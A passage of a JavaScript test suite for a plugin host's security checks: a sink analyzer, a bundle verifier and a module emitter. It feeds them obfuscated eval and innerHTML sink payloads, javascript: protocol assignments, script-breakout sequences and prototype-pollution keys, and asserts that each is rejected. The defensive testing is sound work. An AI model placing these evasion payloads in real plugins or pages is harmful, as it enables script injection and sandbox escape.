    const exclSnap = snapshotRendererBundleInMemory(exclPlug, {
      rootDir: 'src',
      entryFile: 'index.js',
      format: 'cjs',
      excludeDirs: ['ignored'],
    });
    assert.deepEqual(Array.from(exclSnap.files.keys()), ['index.js']);

    // 3. Invalid JSON inside bundle fails closed
    const badJsonPlug = path.join(tmpDir, 'bad-json');
    fs.mkdirSync(path.join(badJsonPlug, 'src'), { recursive: true });
    fs.writeFileSync(path.join(badJsonPlug, 'src', 'index.js'), 'module.exports = () => {};\n', 'utf8');
    fs.writeFileSync(path.join(badJsonPlug, 'src', 'broken.json'), '{not-json', 'utf8');
    assert.throws(
      () => snapshotRendererBundleInMemory(badJsonPlug, { rootDir: 'src', entryFile: 'index.js', format: 'cjs' }),
      /JSON|SyntaxError|Unexpected|ERR_/i
    );

    // 4. Single file exceeding 2 MiB limit fails closed
    const bigPlug = path.join(tmpDir, 'big-file');
    fs.mkdirSync(path.join(bigPlug, 'src'), { recursive: true });
    fs.writeFileSync(path.join(bigPlug, 'src', 'index.js'), 'module.exports = () => {};\n', 'utf8');
    fs.writeFileSync(path.join(bigPlug, 'src', 'huge.js'), `// ${'a'.repeat(2 * 1024 * 1024 + 64)}\n`, 'utf8');
    assert.throws(
      () => snapshotRendererBundleInMemory(bigPlug, { rootDir: 'src', entryFile: 'index.js', format: 'cjs' }),
      /ERR_BUNDLE_SIZE_LIMIT_EXCEEDED/
    );

    // 5. File count exceeding MAX_BUNDLE_FILES (256) fails closed
    const manyPlug = path.join(tmpDir, 'many-files');
    fs.mkdirSync(path.join(manyPlug, 'src'), { recursive: true });
    fs.writeFileSync(path.join(manyPlug, 'src', 'index.js'), 'module.exports = () => {};\n', 'utf8');
    for (let i = 0; i < 257; i += 1) {
      fs.writeFileSync(path.join(manyPlug, 'src', `m${String(i).padStart(3, '0')}.js`), `exports.v = ${i};\n`, 'utf8');
    }
    assert.throws(
      () => snapshotRendererBundleInMemory(manyPlug, { rootDir: 'src', entryFile: 'index.js', format: 'cjs' }),
      /ERR_BUNDLE_FILE_LIMIT_EXCEEDED/
    );
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-33: js-sink-analyzer unified bound-call/bound-fn merging joins multi-branch argument lattices without losing sink reachability', () => {
  // 1. Multiple bound function variants on same callee with identical and differing bound args join in place
  const multiBoundFnSrc = [
    'function runSink(prefix, suffix) { return globalThis[prefix + suffix]("1"); }',
    'let fn = runSink.bind(null, "ev");',
    'if (Math.random() > 0.2) fn = runSink.bind(null, "ev");',
    'if (Math.random() > 0.4) fn = runSink.bind(null, "safe");',
    'if (Math.random() > 0.6) fn = runSink.bind(null, "other");',
    'if (Math.random() > 0.8) fn = runSink.bind(null, "ev", "al");',
    'fn("al");',
  ].join('\n');
  const res1 = agAddonCli.scanUnsafeSinksAst(multiBoundFnSrc);
  assert.equal(res1.ok, false, 'Expected joined bound function variants to still detect eval sink');

  // 2. Cross-module bound method export joined across branches reaches globalThis sink
  const mods = new Map([
    [
      'b.js',
      [
        'const a = "ev";',
        'const b = "safe";',
        'let getter = a.concat.bind(a, "al");',
        'if (Math.random() > 0.25) getter = a.concat.bind(a, "al");',
        'if (Math.random() > 0.5) getter = b.concat.bind(b, "1");',
        'if (Math.random() > 0.75) getter = b.concat.bind(b, "2");',
        'exports.getName = getter;',
      ].join('\n'),
    ],
    ['index.js', 'const b = require("./b"); module.exports = () => globalThis[b.getName()]("1");'],
  ]);
  const res2 = analyzeModuleGraph(mods, 'index.js');
  assert.equal(res2.ok, false, 'Expected cross-module bound method join to detect eval sink');

  // 3. ag-addon desktop-only surface targeting and --from-esm with leading './' + trailing '/'
  const tmpDir = makeTempDir('extenra-v600-desk-');
  try {
    const deskProj = path.join(tmpDir, 'desktop-only');
    fs.mkdirSync(path.join(deskProj, 'esm'), { recursive: true });
    fs.writeFileSync(path.join(deskProj, 'esm', 'index.mjs'), 'export default function(ctx) { ctx.events.emit("d", {}); }\n', 'utf8');
    fs.writeFileSync(
      path.join(deskProj, 'addon-manifest.json'),
      JSON.stringify(
        createV4Manifest({
          pluginId: 'com.ex.deskonly',
          compatibility: { surfaces: ['desktop'] },
        }),
        null,
        2
      ),
      'utf8'
    );
    assert.equal(agAddonCli.cmdBuildOrPack(deskProj, 'build', { fromEsm: './esm/' }).ok, false);
    assert.equal(agAddonCli.cmdBuildOrPack(deskProj, 'build', { fromEsm: 'esm/' }).ok, false);
    const deskBuild = agAddonCli.cmdBuildOrPack(deskProj, 'build', { fromEsm: 'esm' });
    assert.equal(deskBuild.ok, true, `Expected desktop-only --from-esm build ok: ${JSON.stringify(deskBuild.errors)}`);
    const distCheck = agAddonCli.cmdCheck(path.join(deskProj, 'dist'));
    assert.equal(distCheck.ok, true, `Expected desktop-only dist check ok: ${JSON.stringify(distCheck.errors)}`);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-34: js-sink-analyzer blocks regex replace callbacks, Annex B __lookupSetter__/__lookupGetter__, and reflective protocol URI sinks', () => {
  // 1. Regex replace/replaceAll callback vectors fail closed (single-file and cross-module)
  const regexCallbackPayloads = [
    "const k = 'x'.replace(/[a-z]/, (m) => ({ x: 'eval', '[a-z]': 'safe' })[m]); globalThis[k]('1');",
    "const k = 'x'.replace(/./, (m) => ({ x: 'innerHTML', '.': 'id' })[m]); document.body[k] = '<b>x</b>';",
    "const k = 'eval'.replace(/(ev)(al)/, (m, a, b) => (a ? a + b : 'safe')); globalThis[k]('1');",
    "const k = 'x'.replaceAll(/[a-z]/g, (m) => ({ x: 'eval', '[a-z]': 'safe' })[m]); globalThis[k]('1');",
  ];
  for (const src of regexCallbackPayloads) {
    assert.equal(agAddonCli.scanUnsafeSinksAst(src).ok, false, `Expected regex replace callback rejection: ${src}`);
  }
  const graphRegexRes = analyzeModuleGraph(
    new Map([
      ['a.js', "exports.getKey = () => 'x'.replace(/[a-z]/, (m) => ({ x: 'eval', '[a-z]': 'safe' })[m]);"],
      ['index.js', "const { getKey } = require('./a'); module.exports = () => globalThis[getKey()]('1');"],
    ]),
    'index.js'
  );
  assert.equal(graphRegexRes.ok, false);

  // 2. Annex B __lookupSetter__ / __lookupGetter__ vectors (direct, prototype, .call, Reflect.apply, cross-module)
  const lookupAccessorPayloads = [
    "document.body.__lookupSetter__('innerHTML').call(document.body, '<b>x</b>');",
    "Element.prototype.__lookupSetter__('innerHTML').call(document.body, '<b>x</b>');",
    "Object.prototype.__lookupSetter__.call(document.body, 'innerHTML').call(document.body, '<b>x</b>');",
    "Reflect.apply(Object.prototype.__lookupSetter__, document.body, ['innerHTML']).call(document.body, '<b>x</b>');",
    "HTMLIFrameElement.prototype.__lookupSetter__('srcdoc').call(el, '<b>x</b>');",
    "document.__lookupSetter__('location').call(document, 'javascript:void(0)');",
    "const k = 'in' + 'XXXX'.replace('XXXX', () => 'nerHTML'); document.body.__lookupSetter__(k).call(document.body, '<b>x</b>');",
  ];
  for (const src of lookupAccessorPayloads) {
    assert.equal(agAddonCli.scanUnsafeSinksAst(src).ok, false, `Expected lookup accessor rejection: ${src}`);
  }
  const graphLookupRes = analyzeModuleGraph(
    new Map([
      ['a.js', "exports.setHtml = (el, v) => el.__lookupSetter__('innerHTML').call(el, v);"],
      ['index.js', "const { setHtml } = require('./a'); module.exports = () => setHtml(document.body, '<b>x</b>');"],
    ]),
    'index.js'
  );
  assert.equal(graphLookupRes.ok, false);

  // 3. Reflective protocol URI sinks (Reflect.set, Object.assign, defineProperty, defineProperties, cross-module)
  const protocolPayloads = [
    "Reflect.set(location, 'protocol', 'javascript:');",
    "Reflect.set(location, 'protocol', 'javascript');",
    "Object.assign(location, { protocol: 'javascript:' });",
    "Object.defineProperty(location, 'protocol', { value: 'javascript:' });",
    "Object.defineProperties(location, { protocol: { value: 'javascript:' } });",
    "const a = document.createElement('a'); Reflect.set(a, 'protocol', 'javascript:');",
    "const a = document.createElement('a'); Object.assign(a, { protocol: 'javascript:' });",
  ];
  for (const src of protocolPayloads) {
    assert.equal(agAddonCli.scanUnsafeSinksAst(src).ok, false, `Expected protocol sink rejection: ${src}`);
  }
  const graphProtoRes = analyzeModuleGraph(
    new Map([
      ['a.js', "exports.p = 'javascript:';"],
      ['index.js', "const { p } = require('./a'); module.exports = () => Reflect.set(location, 'protocol', p);"],
    ]),
    'index.js'
  );
  assert.equal(graphProtoRes.ok, false);

  // 4. String.prototype.replace callback edge boundaries (multi-param, bound callback, non-static pattern)
  const replaceCallbackEdges = [
    "const k = 'eval'.replace('a', (m, offset) => m); globalThis[k]('1');",
    "const fn = ((p, m) => p + m).bind(null, 'ev'); const k = 'al'.replace('al', fn); globalThis[k]('1');",
    "function run(pat) { const k = 'ev'.replace(pat, () => 'al'); globalThis[k]('1'); }",
  ];
  for (const src of replaceCallbackEdges) {
    assert.equal(agAddonCli.scanUnsafeSinksAst(src).ok, false, `Expected callback replace rejection: ${src}`);
  }
});

test('TC-V600-35: plugin-module-emitter enforces raw forbidden sequences before shebang stripping and rejects all 5 breakout sequences directly', () => {
  // 1. Hashbang + U+2028/U+2029 parser differential and </script bypass vectors
  const shebangVectors = [
    '#!foo\u2028</script>\nmodule.exports = {};',
    '#!foo\u2028/*\nglobalThis.__p = 1;\n//*/\nmodule.exports = {};',
    '#!foo\u2029module.exports = {};',
  ];
  for (const src of shebangVectors) {
    assert.throws(() => preprocessModuleSource(src, 'index.js'), /ERR_BUNDLE_SYNTAX_INVALID/);
    assert.throws(
      () =>
        emitRegisterModulesFunctionSource(
          { files: new Map([['index.js', { buf: Buffer.from(src, 'utf8') }]]), entryKey: 'index.js' },
          { surface: 'remote' }
        ),
      /ERR_BUNDLE_SYNTAX_INVALID/
    );
  }

  // 2. Direct emitRegisterModulesFunctionSource check for every forbidden raw sequence (kills FORBIDDEN_RAW_SOURCE_RE mutations)
  const rawForbiddenSamples = [
    'const s = "</script>"; module.exports = s;',
    'const s = "</SCRIPT>"; module.exports = s;',
    'const s = "<!--"; module.exports = s;',
    'const s = "-->"; module.exports = s;',
    'const s = "\u2028"; module.exports = s;',
    'const s = "\u2029"; module.exports = s;',
  ];
  for (const src of rawForbiddenSamples) {
    assert.throws(
      () =>
        emitRegisterModulesFunctionSource(
          { files: new Map([['index.js', { buf: Buffer.from(src, 'utf8') }]]), entryKey: 'index.js' },
          { surface: 'remote' }
        ),
      /ERR_BUNDLE_SYNTAX_INVALID/,
      `Expected forbidden sequence rejection for: ${src}`
    );
  }
});

test('TC-V600-36: verifyRemoteBundleAst blocks host-closure descriptors, registerModules param capture, dangerous JSON keys/BigInt, and computed boot warn members', () => {
  const validBody = `function(${REMOTE_PARAM_STR}) { 'use strict'; module.exports = function() {}; }`;

  // 1. Host bundle descriptor inside host closure capturing __capturedGm
  const hostClosureSrc = `
    (function(__hostMods, __packedAddons) {
      'use strict';
      const __capturedGm = { GM_xmlhttpRequest() {} };
      const PACKED_ADDONS = Object.freeze([{
        pluginMeta: { pluginId: "com.ex.hcap" },
        entryKey: "index.js",
        registerModules: function(defineJs, defineJson) {
          'use strict';
          defineJs("index.js", function(${REMOTE_PARAM_STR}) {
            'use strict';
            module.exports = function() { __capturedGm.GM_xmlhttpRequest({}); };
          });
        }
      }]);
      void PACKED_ADDONS;
    })({}, Object.freeze([]));
  `;
  assert.equal(verifyRemoteBundleAst(hostClosureSrc, { isHostBundle: true }).ok, false);

  // 1b. Host bundle canonical 2nd IIFE argument capturing top-level outer binding or registerModules params (defineJs/defineJson)
  const hostOuterLexicalSrc = `
    const __leakedSecret = { token: 'secret' };
    (function(__hostMods, __packedAddons) {
      'use strict';
      void __hostMods;
      void __packedAddons;
    })({}, Object.freeze([{
      pluginMeta: { pluginId: "com.ex.outercap" },
      entryKey: "index.js",
      registerModules: function(defineJs, defineJson) {
        'use strict';
        defineJs("index.js", function(${REMOTE_PARAM_STR}) {
          'use strict';
          module.exports = function() { return __leakedSecret.token; };
        });
      }
    }]));
  `;
  const outerLexRes = verifyRemoteBundleAst(hostOuterLexicalSrc, { isHostBundle: true });
  assert.equal(outerLexRes.ok, false);
  assert.ok(outerLexRes.violations.some((v) => v.includes('FORBIDDEN_OUTER_LEXICAL_CAPTURE')));

  const hostDefineParamCaptureSrc = `
    (function(__hostMods, __packedAddons) {
      'use strict';
      void __hostMods;
      void __packedAddons;
    })({}, Object.freeze([{
      pluginMeta: { pluginId: "com.ex.defparamcap" },
      entryKey: "index.js",
      registerModules: function(defineJs, defineJson) {
        'use strict';
        defineJs("index.js", function(${REMOTE_PARAM_STR}) {
          'use strict';
          module.exports = function() { return [defineJs, defineJson]; };
        });
      }
    }]));
  `;
  const defParamRes = verifyRemoteBundleAst(hostDefineParamCaptureSrc, { isHostBundle: true });
  assert.equal(defParamRes.ok, false);
  assert.ok(defParamRes.violations.some((v) => v.includes('FORBIDDEN_OUTER_LEXICAL_CAPTURE')));

  // 2. Non-host module capturing registerModules parameter defineJs / defineJson
  const captureDefineJsSrc = `
    (function(d) {
      'use strict';
      const rt = globalThis.__addonHostRemoteRuntime;
      if (!rt) { return; }
      rt.registerAddon(d);
    })({
      pluginMeta: { pluginId: "com.ex.defcap" },
      entryKey: "index.js",
      registerModules: function(defineJs, defineJson) {
        'use strict';
        defineJs("index.js", function(${REMOTE_PARAM_STR}) {
          'use strict';
          module.exports = function() { return defineJs; };
        });
      }
    });
  `;
  assert.equal(verifyRemoteBundleAst(captureDefineJsSrc).ok, false);

  // 3. Static JSON literal forbidden keys (__proto__, constructor, prototype) and BigInt literal (1n)
  const wrapMeta = (metaExpr) => `
    (function(d) {
      'use strict';
      const rt = globalThis.__addonHostRemoteRuntime;
      if (!rt) { return; }
      rt.registerAddon(d);
    })({
      pluginMeta: ${metaExpr},
      entryKey: "index.js",
      registerModules: function(defineJs, defineJson) {
        'use strict';
        defineJs("index.js", ${validBody});
      }
    });
  `;
  assert.equal(verifyRemoteBundleAst(wrapMeta('{ "__proto__": { trustLevel: "trusted" } }')).ok, false);
  assert.equal(verifyRemoteBundleAst(wrapMeta('{ "constructor": 1 }')).ok, false);
  assert.equal(verifyRemoteBundleAst(wrapMeta('{ "prototype": 1 }')).ok, false);
  assert.equal(verifyRemoteBundleAst(wrapMeta('{ count: 1n }')).ok, false);

  // 4. Computed err[message] inside boot catch console.warn guard
  const computedWarnSrc = `
    (function(d) {
      'use strict';
      const rt = globalThis.__addonHostRemoteRuntime;
      if (!rt) { return; }
      rt.registerAddon(d);
      Promise.resolve(rt.bootRemoteWebHost()).catch(function(err) {
        if (typeof console !== 'undefined' && typeof console.warn === 'function') {
          console.warn('[extenra]', err && err[message] ? err[message] : String(err));
        }
      });
    })({
      pluginMeta: { pluginId: "com.ex.cwarn" },
      entryKey: "index.js",
      registerModules: function(defineJs, defineJson) {
        'use strict';
        defineJs("index.js", ${validBody});
      }
    });
  `;
  assert.equal(verifyRemoteBundleAst(computedWarnSrc).ok, false);
});

test('TC-V600-37: kernel-bundle, Remote Web transport, storage-v3, and UI callbacks resist Symbol.split, Symbol.species, Object.prototype.then, and non-Error throws', async () => {
  // 1. Isolated process test against committed dist/runtime/renderer/kernel-bundle.cjs for Symbol.split & Symbol.species immunity
  const kernelBundlePath = path.resolve(__dirname, '..', '..', 'dist', 'runtime', 'renderer', 'kernel-bundle.cjs');
  const resVm = await runIsolatedNodeCjs(
    `'use strict';
const fs = require('node:fs');
const payload = JSON.parse(fs.readFileSync(process.argv[2], 'utf8'));
const origJsonStringify = JSON.stringify;
const writeOut = process.stdout.write.bind(process.stdout);
const kernelMod = require(payload.kernelBundlePath);
(async () => {
  const mockDoc = {
    documentElement: { setAttribute() {}, removeAttribute() {}, getAttribute() { return null; } },
    body: { appendChild() {}, removeChild() {} },
    querySelector() { return null; },
    querySelectorAll() { return []; },
    createElement() { return { style: {}, setAttribute() {}, appendChild() {}, remove() {}, addEventListener() {}, removeEventListener() {} }; },
  };
  const k = kernelMod.createRendererKernel(mockDoc, undefined);
  const hostToken = 'v600-37-isolated-token-0123456789';
  const bootRes = k.boot({
    surface: 'desktop',
    hostToken,
    hostBridge: {
      setPortalClaim() {},
      saveSettings() { return Promise.resolve({ ok: true }); },
      reportError() {},
      ping() { return Promise.resolve({ ok: true }); },
    },
  });
  if (!bootRes || !bootRes.ok) throw new Error('boot failed: ' + origJsonStringify(bootRes));
  let splitHits = 0;
  const origSplit = String.prototype[Symbol.split];
  const origSpeciesDesc = Object.getOwnPropertyDescriptor(Array, Symbol.species);
  String.prototype[Symbol.split] = function() { splitHits += 1; return ['hijacked.js']; };
  let speciesHits = 0;
  Object.defineProperty(Array, Symbol.species, {
    configurable: true,
    get() { speciesHits += 1; return Array; }
  });
  try {
    const stagedB = k.stagePluginHandle({ pluginId: 'com.ex.b', displayName: 'B', version: '1.0.0', trustLevel: 'trusted', capabilities: ['renderer'] }, hostToken, null);
    let got = null;
    const runB = await k.runStagedModuleBundle(stagedB.runNonce, (defineJs) => {
      defineJs('helper.js', (m) => { m.exports = { tag: 'REAL_HELPER' }; });
      defineJs('hijacked.js', (m) => { m.exports = { tag: 'HIJACKED' }; });
      defineJs('index.js', (m, _e, req) => { got = req('./helper.js').tag; m.exports = () => {}; });
    }, 'index.js');
    const stagedC = k.stagePluginHandle({ pluginId: 'com.ex.c', displayName: 'C', version: '1.0.0', trustLevel: 'restricted', capabilities: ['renderer'] }, hostToken, null);
    const runC = await k.runStagedModuleBundle(stagedC.runNonce, (defineJs) => {
      defineJs('../escape/../index.js', (m) => { m.exports = () => {}; });
    }, '../escape/../index.js');
    const errs = k.getErrors(hostToken);
    return { splitHits, speciesHits, got, runBOk: runB.ok, runCOk: runC.ok, errsIsArr: Array.isArray(errs) };
  } finally {
    String.prototype[Symbol.split] = origSplit;
    if (origSpeciesDesc) Object.defineProperty(Array, Symbol.species, origSpeciesDesc);
    else delete Array[Symbol.species];
  }
})().then(
  (res) => writeOut(origJsonStringify(res) + '\\n'),
  (err) => { process.stderr.write((err && err.stack ? err.stack : String(err)) + '\\n'); process.exit(1); }
);
`,
    { kernelBundlePath }
  );
  assert.equal(resVm.splitHits, 0);
  assert.equal(resVm.speciesHits, 0);
  assert.equal(resVm.got, 'REAL_HELPER');
  assert.equal(resVm.runBOk, true);
  assert.equal(resVm.runCOk, false);
  assert.equal(resVm.errsIsArr, true);

  // 2. Remote Web createRemoteHostTransport shadows Object.prototype.then before freeze
  const { createRemoteHostTransport } = require('../../src/adapters/remote-web/remote-host-transport');
  const transport = createRemoteHostTransport({ win: { location: { origin: 'https://example.com' } } });
  assert.equal(Object.prototype.hasOwnProperty.call(transport, 'then'), true);
  assert.equal(transport.then, undefined);
  let protoThenHits = 0;
  Object.defineProperty(Object.prototype, 'then', {
    configurable: true,
    writable: true,
    value() {
      protoThenHits += 1;
    },
  });
  try {
    const resolvedTransport = await Promise.resolve(transport);
    assert.equal(resolvedTransport, transport);
    assert.equal(protoThenHits, 0);
  } finally {
    delete Object.prototype.then;
  }

  // 3. storage-v3 handles non-Error throws without ReferenceError across all catch paths
  const storageErrors = [];
  const throwingLs = {
    getItem() {
      throw 'RAW_GET_ERR';
    },
    setItem() {
      throw 'RAW_SET_ERR';
    },
  };
  const s3Host = createStorageV3(
    { localStorage: throwingLs },
    {
      getHostBridge: () => ({
        getStoragePersistenceMode() {
          throw 'RAW_MODE_ERR';
        },
        writePluginStorage() {
          return Promise.resolve({ ok: true });
        },
      }),
      onError(pid, msg) {
        storageErrors.push({ pid, msg });
      },
    }
  );
  const psHost = s3Host.createPluginStorage('com.ex.s3host', { maxBytes: 4096 });
  assert.equal(psHost.getPersistenceMode(), 'host-file');
  assert.equal(storageErrors.some((e) => e.msg.includes('RAW_MODE_ERR')), true);

  const s3Local = createStorageV3(
    { localStorage: throwingLs },
    {
      getHostBridge: () => null,
      onError(pid, msg) {
        storageErrors.push({ pid, msg });
      },
    }
  );
  const psLocal = s3Local.createPluginStorage('com.ex.s3local', { maxBytes: 4096 });
  assert.equal(psLocal.getPersistenceMode(), 'local-storage');
  await assert.rejects(() => psLocal.set('k', 'v'), /ERR_STORAGE_WRITE_FAILED/);
  assert.equal(storageErrors.some((e) => e.msg.includes('RAW_GET_ERR')), true);
  assert.equal(storageErrors.some((e) => e.msg.includes('RAW_SET_ERR')), true);

  // 4. ui-schema-renderer & toast-manager report isolated callback errors to onError
  const uiCallbackErrors = [];
  const host = createTestHost({ surface: 'desktop' });
  const container = host.doc.createElement('div');
  const ctrl = createSchemaUiController(host.doc, container, {
    tree: {
      type: 'stack',
      children: [{ type: 'button', id: 'btn1', label: 'Go', actionId: 'act1' }],
    },
    onAction() {
      throw new Error('ACTION_BOOM');
    },
    onError(err, kind) {
      uiCallbackErrors.push({ kind, msg: err && err.message });
    },
  });
  const btn = container.querySelector('button');
  btn.dispatchEvent({ type: 'click', isTrusted: true, preventDefault() {}, stopPropagation() {} });
  assert.equal(uiCallbackErrors.some((e) => e.kind === 'onAction' && e.msg === 'ACTION_BOOM'), true);
  assert.ok(ctrl.getElementById('btn1'));

  const toastErrors = [];
  const createdButtons = [];
  const origCreateEl = host.doc.createElement.bind(host.doc);
  host.doc.createElement = (tag) => {
    const el = origCreateEl(tag);
    if (String(tag).toLowerCase() === 'button') createdButtons.push(el);
    return el;
  };
  const tm = createToastAndDialogManager(host.doc, host.win, {
    onError(pid, msg) {
      toastErrors.push({ pid, msg });
    },
  });
  tm.showToast(
    { pluginId: 'com.ex.toast', displayName: 'T' },
    {
      message: 'hi',
      action: {
        label: 'Run',
        onClick() {
          throw new Error('TOAST_BOOM');
        },
      },
    }
  );
  const toastBtn = createdButtons.find((b) => b.className === 'ag-toast-btn');
  assert.ok(toastBtn, 'Expected toast action button to be created');
  toastBtn.dispatchEvent({ type: 'click', isTrusted: true, preventDefault() {}, stopPropagation() {} });
  assert.equal(toastErrors.some((e) => e.pid === 'com.ex.toast' && e.msg.includes('TOAST_BOOM')), true);
  tm.dispose();
});

test('TC-V600-38: trust-policy v2 persistence on revoke, async snapshot zero-sync I/O, colon diagnostic preservation, and computeBundleStatVector non-JS hardlink parity', async () => {
  const tmpDir = makeTempDir('extenra-v600-main-');
  try {
    const pluginsRoot = path.join(tmpDir, 'plugins');
    const addonsDir = path.join(tmpDir, 'addons.d');
    const policyPath = path.join(tmpDir, 'trust-policy.json');
    const pluginId = 'com.ex.v2trust';
    const pluginDir = path.join(pluginsRoot, pluginId);
    fs.mkdirSync(path.join(pluginDir, 'src'), { recursive: true });
    fs.mkdirSync(addonsDir, { recursive: true });
    fs.writeFileSync(path.join(pluginDir, 'src', 'index.js'), 'module.exports = () => {};\n', 'utf8');
    const manifest = createV4Manifest({ pluginId, trustLevel: 'trusted' });
    fs.writeFileSync(path.join(addonsDir, `${pluginId}.json`), JSON.stringify(manifest, null, 2), 'utf8');

    // 1. Async snapshot & readVerifiedRendererBundleAsync perform 0 sync FS syscalls
    const asyncSnap = await runWithZeroSyncSpy('snapshotRendererBundleInMemoryAsync+readVerifiedRendererBundleAsync', async () => {
      const snap = await snapshotRendererBundleInMemoryAsync(pluginDir, manifest.entry.rendererBundle);
      const asyncVer = await readVerifiedRendererBundleAsync(
        pluginDir,
        manifest,
        { schemaVersion: 2, approved: { [pluginId]: { rendererBundleSha256: snap.bundleSha256 } } },
        { strictTrustPolicy: true }
      );
      assert.equal(asyncVer.ok, true);
      return snap;
    });

    // 2. approveAddonTrust -> revokeAddonTrust preserves trust-policy.json schemaVersion === 2
    const admin = createHostAdminService({
      addonsDir,
      pluginsRootDir: pluginsRoot,
      trustPolicyPath: policyPath,
      profile: { id: 'test-host', supportedCapabilities: ['renderer', 'mainHook'] },
      planDesktopAddons: () => ({ active: [], disabled: [], rejected: [] }),
      loadRawManifests: () => [{ source: path.join(addonsDir, `${pluginId}.json`), manifest }],
      readCurrentPolicy: () => ({ schemaVersion: 2, approved: {} }),
    });
    const appRes = await admin.approveAddonTrust(pluginId, { expectedRendererBundleSha256: asyncSnap.bundleSha256 });
    assert.equal(appRes.ok, true);
    assert.equal(JSON.parse(fs.readFileSync(policyPath, 'utf8')).schemaVersion, 2);
    const revRes = await admin.revokeAddonTrust(pluginId);
    assert.equal(revRes.ok, true);
    assert.equal(JSON.parse(fs.readFileSync(policyPath, 'utf8')).schemaVersion, 2);

    // 3. computeBundleStatVector rejects non-JS hardlink (nlink=2) and mainHook overlap identically to snapshot
    const outsideNote = path.join(tmpDir, 'outside-note.txt');
    const linkedNote = path.join(pluginDir, 'src', 'note.txt');
    fs.writeFileSync(outsideNote, 'secret', 'utf8');
    fs.linkSync(outsideNote, linkedNote);
    assert.equal(computeBundleStatVector(pluginDir, manifest.entry.rendererBundle), null);
    assert.throws(() => snapshotRendererBundleInMemory(pluginDir, manifest.entry.rendererBundle), /ERR_BUNDLE_SYMLINK_ESCAPE/);

    // 4. Colon-suffixed ERR_BUNDLE_SYMLINK_ESCAPE:<name> is preserved across approveAddonTrust and loadVerifiedMainHookModule
    const symAppRes = await admin.approveAddonTrust(pluginId);
    assert.equal(symAppRes.ok, false);
    assert.equal(symAppRes.reason, 'ERR_BUNDLE_SYMLINK_ESCAPE');

    const mhRes = loadVerifiedMainHookModule(
      path.join(pluginDir, 'hook.js'),
      pluginDir,
      manifest,
      { schemaVersion: 2, approved: { [pluginId]: { mainHookBundleSha256: 'a'.repeat(64) } } },
      { strictTrustPolicy: true }
    );
    assert.equal(mhRes.ok, false);
    assert.equal(mhRes.reason, 'ERR_BUNDLE_SYMLINK_ESCAPE');
    fs.unlinkSync(linkedNote);

    // 5. computeBundleStatVector rejects mainHookScript overlap inside rendererBundle rootDir
    assert.equal(computeBundleStatVector(pluginDir, manifest.entry.rendererBundle, { mainHookScript: 'src/hook.js' }), null);

    // 6. Async snapshot covers nested subdirs, excludeDirs, missing roots/entry, non-dir root, and mainHook overlap
    fs.mkdirSync(path.join(pluginDir, 'src', 'sub'), { recursive: true });
    fs.writeFileSync(path.join(pluginDir, 'src', 'sub', 'helper.js'), 'module.exports = { v: 1 };\n', 'utf8');
    fs.mkdirSync(path.join(pluginDir, 'src', 'ignored'), { recursive: true });
    fs.writeFileSync(path.join(pluginDir, 'src', 'ignored', 'skip.js'), 'module.exports = {};\n', 'utf8');
    const nestedAsync = await snapshotRendererBundleInMemoryAsync(pluginDir, {
      ...manifest.entry.rendererBundle,
      excludeDirs: ['ignored'],
    });
    assert.equal(nestedAsync.files.has('sub/helper.js'), true);
    assert.equal(nestedAsync.files.has('ignored/skip.js'), false);
    await assert.rejects(
      () => snapshotRendererBundleInMemoryAsync(path.join(tmpDir, 'no-such-plugin'), manifest.entry.rendererBundle),
      /ERR_BUNDLE_ROOT_NOT_FOUND/
    );
    await assert.rejects(
      () => snapshotRendererBundleInMemoryAsync(pluginDir, { rootDir: 'missing-dir', entryFile: 'index.js', format: 'cjs' }),
      /ERR_BUNDLE_ROOT_NOT_FOUND/
    );
    await assert.rejects(
      () => snapshotRendererBundleInMemoryAsync(pluginDir, { rootDir: 'src', entryFile: 'no-such.js', format: 'cjs' }),
      /ERR_BUNDLE_MODULE_NOT_FOUND/
    );
    await assert.rejects(
      () => snapshotRendererBundleInMemoryAsync(pluginDir, manifest.entry.rendererBundle, { mainHookScript: 'src/hook.js' }),
      /ERR_RENDERER_BUNDLE_OVERLAP_FORBIDDEN/
    );
    fs.writeFileSync(path.join(pluginDir, 'not-a-dir'), 'file', 'utf8');
    await assert.rejects(
      () => snapshotRendererBundleInMemoryAsync(pluginDir, { rootDir: 'not-a-dir', entryFile: 'index.js', format: 'cjs' }),
      /ERR_BUNDLE_SYMLINK_ESCAPE/
    );

    // 7. readVerifiedRendererBundleAsync error boundaries + async snapshot case collision & inode swap guards
    const missingEntryVer = await readVerifiedRendererBundleAsync(
      pluginDir,
      { ...manifest, entry: {} },
      { schemaVersion: 2, approved: {} },
      { strictTrustPolicy: true }
    );
    assert.equal(missingEntryVer.ok, false);
    assert.equal(missingEntryVer.reason, 'ERR_MISSING_RENDERER_ENTRY');

    const missingRootVer = await readVerifiedRendererBundleAsync(
      path.join(tmpDir, 'no-such-plugin'),
      manifest,
      { schemaVersion: 2, approved: {} },
      { strictTrustPolicy: true }
    );
    assert.equal(missingRootVer.ok, false);
    assert.equal(missingRootVer.reason, 'ERR_BUNDLE_ROOT_NOT_FOUND');
    assert.equal(missingRootVer.diagnostic.code, 'ERR_BUNDLE_ROOT_NOT_FOUND');

    // Stubbed async readdir case collision & inode swap TOCTOU fail closed
    const dupFile = path.join(pluginDir, 'src', 'DUP.js');
    fs.writeFileSync(dupFile, 'module.exports = 1;\n', 'utf8');
    const origReaddirAsync = fs.promises.readdir;
    fs.promises.readdir = async (p, opts) => {
      if (String(p).endsWith(path.join(pluginId, 'src'))) {
        return [
          { name: 'dup.js', isSymbolicLink: () => false },
          { name: 'DUP.js', isSymbolicLink: () => false },
        ];
      }
      return origReaddirAsync.call(fs.promises, p, opts);
    };
    try {
      await assert.rejects(
        () => snapshotRendererBundleInMemoryAsync(pluginDir, manifest.entry.rendererBundle),
        /ERR_RENDERER_BUNDLE_CASE_COLLISION/
      );
    } finally {
      fs.promises.readdir = origReaddirAsync;
      fs.unlinkSync(dupFile);
    }

    const origLstatAsync = fs.promises.lstat;
    let indexLstatCalls = 0;
    fs.promises.lstat = async (p, opts) => {
      const st = await origLstatAsync.call(fs.promises, p, opts);
      if (String(p).endsWith(path.join('src', 'index.js'))) {
        indexLstatCalls += 1;
        if (indexLstatCalls === 2) {
          return { ...st, isSymbolicLink: () => false, isFile: () => true, isDirectory: () => false, dev: st.dev, ino: st.ino + 1n, nlink: 1n, size: st.size };
        }
      }
      return st;
    };
    try {
      await assert.rejects(
